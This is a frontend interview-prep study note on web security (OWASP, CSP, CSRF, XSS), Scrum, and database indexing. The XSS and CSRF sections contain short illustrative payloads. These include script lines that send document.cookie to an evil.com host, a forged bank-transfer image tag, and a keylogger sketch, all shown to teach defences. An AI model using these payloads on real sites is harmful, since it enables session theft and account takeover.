> [!tip] Это справочник
> Учить и повторять — по новым страницам: [[00 Frontend]]. Здесь — полные детали, на которые ведут ссылки «Подробно в справочнике».

# Frontend Interview Prep — General & Other Topics

> **File purpose:** Interview preparation covering Security, Agile methodology, and database awareness topics.
> **Related files:** [[interview-architecture]] | [[interview-testing-quality]] | [[interview-README]]

---

## Table of Contents

### Security

| # | Topic | Difficulty |
|---|-------|------------|
| 1 | [[#1. Security Vulnerabilities Overview — OWASP\|Security Vulnerabilities — OWASP]] | 🟡 Medium |
| 2 | [[#2. Content Security Policy (CSP)\|Content Security Policy (CSP)]] | 🔴 Hard |
| 3 | [[#3. CSRF — Cross-Site Request Forgery\|CSRF]] | 🟡 Medium |
| 4 | [[#4. XSS — Cross-Site Scripting\|XSS]] | 🔴 Hard |

### Methodology

| # | Topic | Difficulty |
|---|-------|------------|
| 5 | [[#5. Agile / Scrum Methodology\|Agile / Scrum Methodology]] | 🟡 Medium |

### Database Awareness

| # | Topic | Difficulty |
|---|-------|------------|
| 6 | [[#6. DB Index and Composite Index\|DB Index and Composite Index]] | 🟡 Medium |

---

## Security

---

## 1. Security Vulnerabilities Overview — OWASP
**Difficulty:** 🟡 Medium

### What is OWASP?
The **Open Web Application Security Project** is a non-profit foundation that publishes the **OWASP Top 10** — the most critical web application security risks, updated every few years.

### OWASP Top 10 (2021) — frontend-relevant risks

| # | Risk | Frontend relevance |
|---|---|---|
| A01 | **Broken Access Control** | Client-side route guards are not real security; validate on the server |
| A02 | **Cryptographic Failures** | Never store sensitive data in localStorage without encryption |
| A03 | **Injection (inc. XSS)** | Sanitise all user input before inserting into the DOM |
| A04 | **Insecure Design** | Build security into architecture, not bolted on |
| A05 | **Security Misconfiguration** | Missing security headers (CSP, HSTS, X-Frame-Options) |
| A06 | **Vulnerable Components** | Outdated npm packages with known CVEs (`npm audit`) |
| A07 | **Auth Failures** | Insecure token storage, missing HTTPS |
| A08 | **Software Integrity Failures** | Loading scripts from untrusted CDNs without SRI hashes |
| A09 | **Logging Failures** | Logging sensitive data (passwords, tokens) to the console |
| A10 | **SSRF** | Less relevant frontend-side |

### Practical checklist for frontend developers
```
✓ Use HTTPS everywhere
✓ Validate and sanitise all user input (server AND client)
✓ Use HttpOnly cookies for tokens (not localStorage)
✓ Set security headers: CSP, HSTS, X-Content-Type-Options, X-Frame-Options
✓ Subresource Integrity (SRI) for third-party scripts
✓ Keep dependencies updated (Dependabot / Snyk)
✓ Never log sensitive data
✓ Enforce CORS correctly on the server
```

> [!tip] Interview Answer Template
> "OWASP Top 10 is the industry-standard list of the most critical web security risks. As a frontend developer, the most relevant ones are XSS (injection), CSRF, broken access control (client-side guards are not real security — always validate server-side), and security misconfiguration (missing HTTP security headers). I defend against these by sanitising all input, using HttpOnly cookies for auth tokens, setting a strict CSP, and running npm audit to catch vulnerable dependencies."

---

## 2. Content Security Policy (CSP)
**Difficulty:** 🔴 Hard

### What it is
CSP is an HTTP response header that tells the browser which **sources** are allowed to load for scripts, styles, images, fonts, and other resources. It is a defence-in-depth layer against XSS: the primary defence is context-aware output encoding/escaping (and sanitising any HTML you must render); CSP limits the damage if an injection slips through.

### How it works
```http
Content-Security-Policy: default-src 'self'; script-src 'self' https://cdn.example.com; style-src 'self' 'unsafe-inline'; img-src *; report-uri /csp-report
```

### Directives reference

| Directive | Controls |
|---|---|
| `default-src` | Fallback for all resource types |
| `script-src` | JavaScript sources |
| `style-src` | CSS sources |
| `img-src` | Image sources |
| `connect-src` | fetch, XHR, WebSocket targets |
| `frame-src` | iframe sources |
| `font-src` | Font sources |
| `report-uri` | Where to POST violations |

### Source values

| Value | Meaning |
|---|---|
| `'self'` | Same origin only |
| `'none'` | Block all |
| `'unsafe-inline'` | Allow inline `<script>` and `style=""` — AVOID |
| `'unsafe-eval'` | Allow `eval()` — AVOID |
| `'nonce-{random}'` | Allow inline with matching nonce |
| `https://cdn.example.com` | Specific trusted domain |

### Using nonces (recommended for inline scripts)
```html
<!-- Server generates a random nonce per request -->
<meta http-equiv="Content-Security-Policy" content="script-src 'nonce-abc123'">

<!-- Only this specific script is allowed to execute -->
<script nonce="abc123">
  console.log('This is allowed');
</script>

<!-- This will be blocked — no nonce -->
<script>alert('XSS')</script>
```

### CSP in React / SPA

```js
// Express.js example — set header server-side
app.use((req, res, next) => {
  res.setHeader(
    'Content-Security-Policy',
    [
      "default-src 'self'",
      "script-src 'self' 'nonce-GENERATED_NONCE'",
      "style-src 'self' 'unsafe-inline'",
      "img-src 'self' data: https:",
      "connect-src 'self' https://api.example.com",
      "font-src 'self' https://fonts.gstatic.com",
    ].join('; ')
  );
  next();
});
```

### CSP Report-Only mode
For rolling out CSP safely — violations are reported but not blocked:
```http
Content-Security-Policy-Report-Only: default-src 'self'; report-uri /csp-report
```

> [!tip] Interview Answer Template
> "CSP is an HTTP header that whitelists which sources can load scripts, styles, and other resources. It's a strong second layer against XSS — the primary defence is output encoding — because even if an attacker injects a script tag, the browser won't execute it unless the source matches the policy. I set script-src to 'self' plus specific trusted CDNs and avoid 'unsafe-inline' by using nonces for any legitimate inline scripts. I always start with Report-Only mode to identify violations before enforcing the policy."

---

## 3. CSRF — Cross-Site Request Forgery
**Difficulty:** 🟡 Medium

### What it is
An attack where a **malicious website** tricks a logged-in user's browser into making an **unintended authenticated request** to another website. The browser automatically sends cookies with the request.

### How it works
```
1. User logs into bank.com — session cookie is set
2. User visits evil.com
3. evil.com contains: <img src="https://bank.com/transfer?to=attacker&amount=1000">
4. Browser sends the request WITH the bank.com cookie
5. Bank.com processes the transfer because the cookie is valid
```

### Why it works
Browsers automatically attach cookies to all requests for the matching domain, regardless of which page triggered the request.

### Defences

#### 1. CSRF Token (Synchronizer Token Pattern)
```html
<!-- Server generates a unique token per session/request -->
<form method="POST" action="/transfer">
  <input type="hidden" name="_csrf" value="RANDOM_TOKEN_HERE">
  <!-- ... -->
</form>
```
```js
// Server validates the token matches the session
app.post('/transfer', (req, res) => {
  if (req.body._csrf !== req.session.csrfToken) {
    return res.status(403).send('CSRF validation failed');
  }
  // proceed
});
```

#### 2. SameSite cookie attribute
```http
Set-Cookie: sessionId=abc123; SameSite=Strict; HttpOnly; Secure
```
- `SameSite=Strict` — cookie is NEVER sent on cross-site requests.
- `SameSite=Lax` — cookie sent on top-level navigation (GET) but not on sub-resource requests.
- `SameSite=None` — cookie always sent (requires `Secure`).

#### 3. Custom request headers
APIs that require a custom header (e.g. `X-Requested-With: XMLHttpRequest`) are safe because browsers don't allow cross-origin requests to set custom headers without CORS preflight.

#### 4. Double Submit Cookie
Client reads a CSRF token from a cookie and submits it in a request header or body parameter. Server compares the two values.

> [!tip] Interview Answer Template
> "CSRF exploits the fact that browsers automatically attach cookies to every request for a domain, even if the request originates from a different site. The attack fools the browser into making an authenticated state-changing request on the user's behalf. The best modern defences are: setting the SameSite=Strict or Lax attribute on cookies (stops the cookie being sent cross-site), CSRF tokens for traditional form submissions, and for SPAs — using Authorization headers instead of cookies for API calls, since custom headers require CORS preflight and cannot be forged cross-site."

---

## 4. XSS — Cross-Site Scripting
**Difficulty:** 🔴 Hard

### What it is
An attacker injects **malicious JavaScript** into a trusted web page, which is then executed in other users' browsers. It is one of the most prevalent web vulnerabilities.

### Three types of XSS

#### Stored XSS (Persistent)
Malicious script is saved in the database and served to every user who views the content.
```
1. Attacker posts a comment: <script>document.location='https://evil.com/steal?c='+document.cookie</script>
2. Server stores this comment
3. Every user who views the comments page executes the attacker's script
```

#### Reflected XSS (Non-Persistent)
Malicious script is embedded in a URL and reflected immediately in the response.
```
https://example.com/search?q=<script>alert(document.cookie)</script>
```

#### DOM-based XSS
The vulnerability is in client-side JavaScript — the attacker controls data that flows into `innerHTML` or `eval`.
```js
// VULNERABLE
const query = new URLSearchParams(location.search).get('q');
document.getElementById('results').innerHTML = `Results for: ${query}`;
// Attacker's URL: /search?q=<img src=x onerror=alert(1)>
```

### Defences

#### 1. Never use innerHTML with user data
```js
// DANGEROUS
element.innerHTML = userInput;

// SAFE
element.textContent = userInput; // auto-escapes HTML
```

#### 2. React's built-in XSS protection
React escapes all JSX content by default:
```jsx
// SAFE — React escapes this
<div>{userInput}</div>

// DANGEROUS — bypasses React's escaping
<div dangerouslySetInnerHTML={{ __html: userInput }} />
```

#### 3. Sanitise before using dangerouslySetInnerHTML
```bash
npm install dompurify
```
```js
import DOMPurify from 'dompurify';

const clean = DOMPurify.sanitize(userHtmlInput);
element.innerHTML = clean;
// OR
<div dangerouslySetInnerHTML={{ __html: DOMPurify.sanitize(content) }} />
```

#### 4. Content Security Policy
```http
Content-Security-Policy: script-src 'self'
```
Even if XSS succeeds, the browser won't execute injected inline scripts.

#### 5. HttpOnly cookies
Cookies marked `HttpOnly` cannot be read by JavaScript — even if XSS executes, `document.cookie` won't include them.

### XSS attack impact
```js
// Typical XSS payload goals:
document.cookie                // steal session cookies
localStorage.getItem('token')  // steal auth tokens
// Send data to attacker's server
fetch('https://evil.com/log?data=' + encodeURIComponent(document.cookie));
// Keylogger
document.addEventListener('keypress', e => sendToAttacker(e.key));
```

> [!tip] Interview Answer Template
> "XSS is an injection attack where malicious JavaScript runs in a victim's browser. There are three types: stored (persisted in the DB), reflected (in the URL), and DOM-based (client-side code sinks user input into innerHTML or eval). In React, I'm protected by default because JSX auto-escapes content — I only need to be careful with dangerouslySetInnerHTML, which I always pair with DOMPurify. Additional layers are a strict CSP (blocks inline script execution) and HttpOnly cookies (so even a successful XSS can't steal session tokens)."

---

## Methodology

---

## 5. Agile / Scrum Methodology
**Difficulty:** 🟡 Medium

### Agile principles
Agile is a set of values and principles (Agile Manifesto, 2001):
- **Individuals and interactions** over processes and tools
- **Working software** over comprehensive documentation
- **Customer collaboration** over contract negotiation
- **Responding to change** over following a plan

### Scrum framework

#### Roles
| Role | Responsibility |
|---|---|
| **Product Owner (PO)** | Owns the product backlog; prioritises features by business value |
| **Scrum Master** | Facilitates the process; removes blockers; coaches the team |
| **Developers** | Self-managing; deliver the increment (called "Development Team" before the 2020 Scrum Guide) |

#### Artefacts
| Artefact | Description |
|---|---|
| **Product Backlog** | Ordered list of all desired work items (user stories, bugs, tech debt) |
| **Sprint Backlog** | Subset of backlog items committed to for the current sprint |
| **Increment** | The sum of all completed sprint backlog items; must be potentially shippable |

#### Events

| Event | Timebox | Purpose |
|---|---|---|
| **Sprint** | 1–4 weeks | Iteration; produces a potentially shippable increment |
| **Sprint Planning** | ≤ 8h (for a one-month sprint; usually shorter for shorter sprints) | Team selects backlog items and plans how to deliver them |
| **Daily Scrum (standup)** | 15 min | Sync on progress, plan for the day, surface blockers |
| **Sprint Review** | ≤ 4h (one-month sprint) | Demo the increment to stakeholders; inspect and adapt the backlog |
| **Sprint Retrospective** | ≤ 3h (one-month sprint) | Team inspects its process and identifies improvements |

#### Sprint flow
```
Product Backlog
    ↓ (Sprint Planning)
Sprint Backlog
    ↓ (Sprint 1–4 weeks)
    → Daily Standups
    → Development + Testing + Review
    ↓
Potentially Shippable Increment
    ↓ (Sprint Review + Retrospective)
Next Sprint
```

### User Stories
```
As a [type of user],
I want [an action],
So that [a benefit].

Example:
As a shopper, I want to filter products by price range,
so that I can find items within my budget.

Acceptance Criteria:
- Given I am on the product listing page
- When I set the price range to £10–£50
- Then only products priced between £10 and £50 are displayed
```

### Story Points & Velocity
- **Story Points** — relative measure of effort (Fibonacci: 1, 2, 3, 5, 8, 13).
- **Velocity** — average story points completed per sprint; used for capacity planning.

> [!tip] Interview Answer Template
> "Scrum is the most common Agile framework. Work is delivered in 1–4 week sprints. The Product Owner prioritises the backlog, the team selects stories in Sprint Planning, holds daily standups to sync, delivers a working increment, and then holds a Review to demo to stakeholders and a Retrospective to improve the process. I find Retrospectives particularly valuable — they're where the team continuously improves how they work together. Key metrics are velocity (story points per sprint) and the burndown chart."

---

## Database Awareness

---

## 6. DB Index and Composite Index
**Difficulty:** 🟡 Medium

### What is a Database Index?
An index is a **data structure** (typically a B-tree) that the database maintains separately from the table data to **speed up read queries**. Think of it like a book's index — instead of scanning every page, you go directly to the reference.

### How it works
```sql
-- Without index: full table scan O(n)
SELECT * FROM users WHERE email = 'alice@example.com';

-- Create an index
CREATE INDEX idx_users_email ON users(email);

-- Now the query uses the index: O(log n) lookup
```

### Trade-offs

| | Benefit | Cost |
|---|---|---|
| Index | Fast reads (SELECT with WHERE, ORDER BY, JOIN) | Slower writes (INSERT, UPDATE, DELETE must update the index) |
| More indexes | More query optimisation options | More storage, slower writes, more maintenance |

### Composite Index
An index on **multiple columns**.

```sql
-- Composite index on (last_name, first_name)
CREATE INDEX idx_name ON users(last_name, first_name);

-- This query CAN use the index (leftmost prefix rule)
SELECT * FROM users WHERE last_name = 'Smith';
SELECT * FROM users WHERE last_name = 'Smith' AND first_name = 'Alice';

-- This query CANNOT efficiently use the index
SELECT * FROM users WHERE first_name = 'Alice'; -- skips the first column
```

### The leftmost prefix rule
A composite index `(A, B, C)` can be used for queries filtering on:
- `A`
- `A, B`
- `A, B, C`

But NOT for queries filtering on `B` alone, `C` alone, or `B, C`.

### Frontend developer context
As a frontend developer you typically don't design database schemas, but you should understand:
- **Slow API responses** are often caused by missing indexes on frequently queried columns.
- **N+1 query problem** — requesting a list of items, then making a separate request per item (common in REST APIs). Solution: use batching or GraphQL.
- **Pagination** — `LIMIT` + `OFFSET` can be slow on large tables; cursor-based pagination using an indexed column is faster.

```js
// Frontend: understanding why this API call might be slow
// GET /api/posts?author=alice&sort=createdAt

// If the DB doesn't have an index on (author, createdAt),
// this query will do a full table scan — resulting in a slow response
// A composite index on (author, createdAt) would make it fast
```

### When to recommend an index (to your backend team)
- Columns used in `WHERE` clauses frequently.
- Columns used in `ORDER BY` (for fast sorting).
- Foreign key columns (used in `JOIN`s).
- Columns with high cardinality (many distinct values — email, ID — benefit more than low-cardinality columns like boolean flags).

> [!tip] Interview Answer Template
> "A database index is a separate data structure that enables fast lookups without scanning the whole table — similar to a book's index. A composite index covers multiple columns and follows the leftmost prefix rule, meaning the query must filter on the leading columns to use the index. As a frontend developer, I care about this because slow API responses are often caused by missing indexes. I've diagnosed performance issues by asking the backend team to run EXPLAIN on a slow query and add an index on the filtered column. The trade-off is that indexes slow down writes and use storage, so they should be added thoughtfully."
